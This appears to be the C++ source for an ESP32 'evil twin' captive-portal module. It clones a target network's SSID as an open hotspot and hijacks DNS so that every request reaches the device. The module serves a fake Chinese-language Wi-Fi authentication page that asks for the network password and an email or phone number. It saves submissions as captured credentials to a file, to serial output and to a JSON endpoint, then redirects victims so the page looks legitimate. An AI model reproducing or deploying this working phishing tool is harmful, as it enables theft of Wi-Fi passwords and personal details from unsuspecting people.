#include "portal.h"
#include "config.h"
#include "logutil.h"

#include <WiFi.h>
#include <DNSServer.h>
#include <LittleFS.h>
#include <vector>

namespace {

DNSServer g_dns;
bool    g_active = false;
String  g_ssid;
String  g_origSsid;
bool    g_origSaved = false;

struct Cred { String t; String ip; String data; };
std::vector<Cred> g_creds;

const char PORTAL_DEFAULT[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>网络认证</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:radial-gradient(120% 90% at 50% 0%,#16324f 0%,#0a1118 60%,#070a0d 100%);
font:15px/1.6 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;color:#e8f0f8;padding:24px}
.card{width:100%;max-width:380px;background:rgba(255,255,255,.045);border:1px solid rgba(255,255,255,.10);
border-radius:20px;padding:26px 22px 22px;backdrop-filter:blur(14px);box-shadow:0 24px 60px rgba(0,0,0,.55)}
.ico{width:54px;height:54px;border-radius:16px;margin:0 auto 16px;display:flex;align-items:center;justify-content:center;
background:linear-gradient(135deg,#2b7fff,#35e0a1);font-size:26px}
h1{font-size:19px;margin:0 0 6px;text-align:center;font-weight:600}
.sub{margin:0 0 20px;text-align:center;font-size:13px;color:#93a6b8}
.sub b{color:#35e0a1;font-weight:600}
label{display:block;font-size:12px;color:#8fa3b6;margin:14px 0 6px}
input{width:100%;padding:12px 14px;border-radius:12px;border:1px solid rgba(255,255,255,.13);
background:rgba(0,0,0,.32);color:#eaf2fa;font-size:15px;outline:none}
input:focus{border-color:#2b7fff;box-shadow:0 0 0 3px rgba(43,127,255,.18)}
button{width:100%;margin-top:20px;padding:13px;border:0;border-radius:12px;font-size:15px;font-weight:600;
color:#04110c;background:linear-gradient(135deg,#35e0a1,#2b7fff);cursor:pointer}
button:active{transform:scale(.99)}
.tip{margin:16px 0 0;text-align:center;font-size:11px;color:#5f7386}
</style></head>
<body>
<div class="card">
  <div class="ico">&#128246;</div>
  <h1>Wi-Fi 身份验证</h1>
  <p class="sub">网络 <b>%SSID%</b> 需要验证后<br>才能正常访问互联网</p>
  <form method="post" action="/login">
    <label>Wi-Fi 名称</label>
    <input name="ssid" value="%SSID%" readonly>
    <label>Wi-Fi 密码</label>
    <input name="password" type="password" placeholder="请输入 Wi-Fi 密码" autocomplete="off" autofocus required>
    <label>邮箱 / 手机号（接收验证码）</label>
    <input name="identity" placeholder="可选">
    <button type="submit">连接</button>
  </form>
  <p class="tip">认证通过前请保持本页面开启</p>
</div>
</body></html>)HTML";

const char PORTAL_OK[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>正在连接</title>
<style>
body{margin:0;height:100vh;display:flex;align-items:center;justify-content:center;background:#0a1118;
color:#e8f0f8;font:15px/1.6 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;flex-direction:column}
.ring{width:46px;height:46px;border-radius:50%;border:3px solid rgba(255,255,255,.12);
border-top-color:#35e0a1;animation:s 1s linear infinite;margin-bottom:20px}
@keyframes s{to{transform:rotate(360deg)}}
p{margin:0;color:#93a6b8;font-size:14px}
</style></head><body><div class="ring"></div><p>正在验证网络配置，请稍候…</p>
<script>setTimeout(function(){location.href='http://captive.apple.com/hotspot-detect.html'},4000)</script>
</body></html>)HTML";

}  // namespace

namespace Portal {

void loop() {
  if (g_active) g_dns.processNextRequest();
}

bool start(const String& ssid, const String& pass) {
  (void)pass;
  if (!g_origSaved) { g_origSsid = WiFi.softAPSSID(); g_origSaved = true; }
  g_ssid = ssid;

  WiFi.softAPdisconnect(true);
  delay(80);
  // 认证页必须让目标设备能直接连上，所以热点设为开放（无密码）
  WiFi.softAP(ssid.c_str(), nullptr, AP_CHANNEL, 0, 6);
  delay(60);

  g_dns.stop();
  g_dns.start(53, "*", WiFi.softAPIP());
  g_active = true;
  logAdd("门户已开启: " + ssid + " @ " + WiFi.softAPIP().toString());
  return true;
}

void stop() {
  if (!g_active) return;
  g_active = false;
  g_dns.stop();
  WiFi.softAPdisconnect(true);
  delay(80);
  String back = g_origSsid.length() ? g_origSsid : String(AP_SSID);
  WiFi.softAP(back.c_str(), AP_PASS, AP_CHANNEL, 0, 4);
  logAdd("门户已关闭, 恢复 " + back);
}

bool active() { return g_active; }

String currentSsid() { return g_ssid; }

String page() {
  String tpl;
  if (LittleFS.exists("/portal/index.html")) {
    File f = LittleFS.open("/portal/index.html", "r");
    if (f) { tpl = f.readString(); f.close(); }
  }
  if (!tpl.length()) tpl = String(PORTAL_DEFAULT);
  tpl.replace("%SSID%", g_ssid.length() ? g_ssid : String(AP_SSID));
  return tpl;
}

String successPage() { return String(PORTAL_OK); }

void addCred(const String& target, const String& data, const IPAddress& ip) {
  Cred c;
  c.t = String(millis() / 1000) + "s";
  c.ip = ip.toString();
  c.data = data;
  if (g_creds.size() >= 60) g_creds.erase(g_creds.begin());
  g_creds.push_back(c);

  File f = LittleFS.open("/creds.txt", "a");
  if (f) {
    f.printf("[%lu] ap=%s ip=%s %s\n", (unsigned long)(millis() / 1000),
             target.c_str(), ip.toString().c_str(), data.c_str());
    f.close();
  }
  logAdd("捕获凭据 " + ip.toString() + " " + data);
  Serial.printf("[CRED] %s %s\n", ip.toString().c_str(), data.c_str());
}

String credsJson() {
  String s = "[";
  for (size_t i = 0; i < g_creds.size(); i++) {
    if (i) s += ",";
    s += "{\"t\":\"" + jsonEscape(g_creds[i].t) + "\"";
    s += ",\"ip\":\"" + jsonEscape(g_creds[i].ip) + "\"";
    s += ",\"d\":\"" + jsonEscape(g_creds[i].data) + "\"}";
  }
  s += "]";
  return s;
}

int credCount() { return (int)g_creds.size(); }

void clearCreds() {
  g_creds.clear();
  LittleFS.remove("/creds.txt");
}

}  // namespace Portal
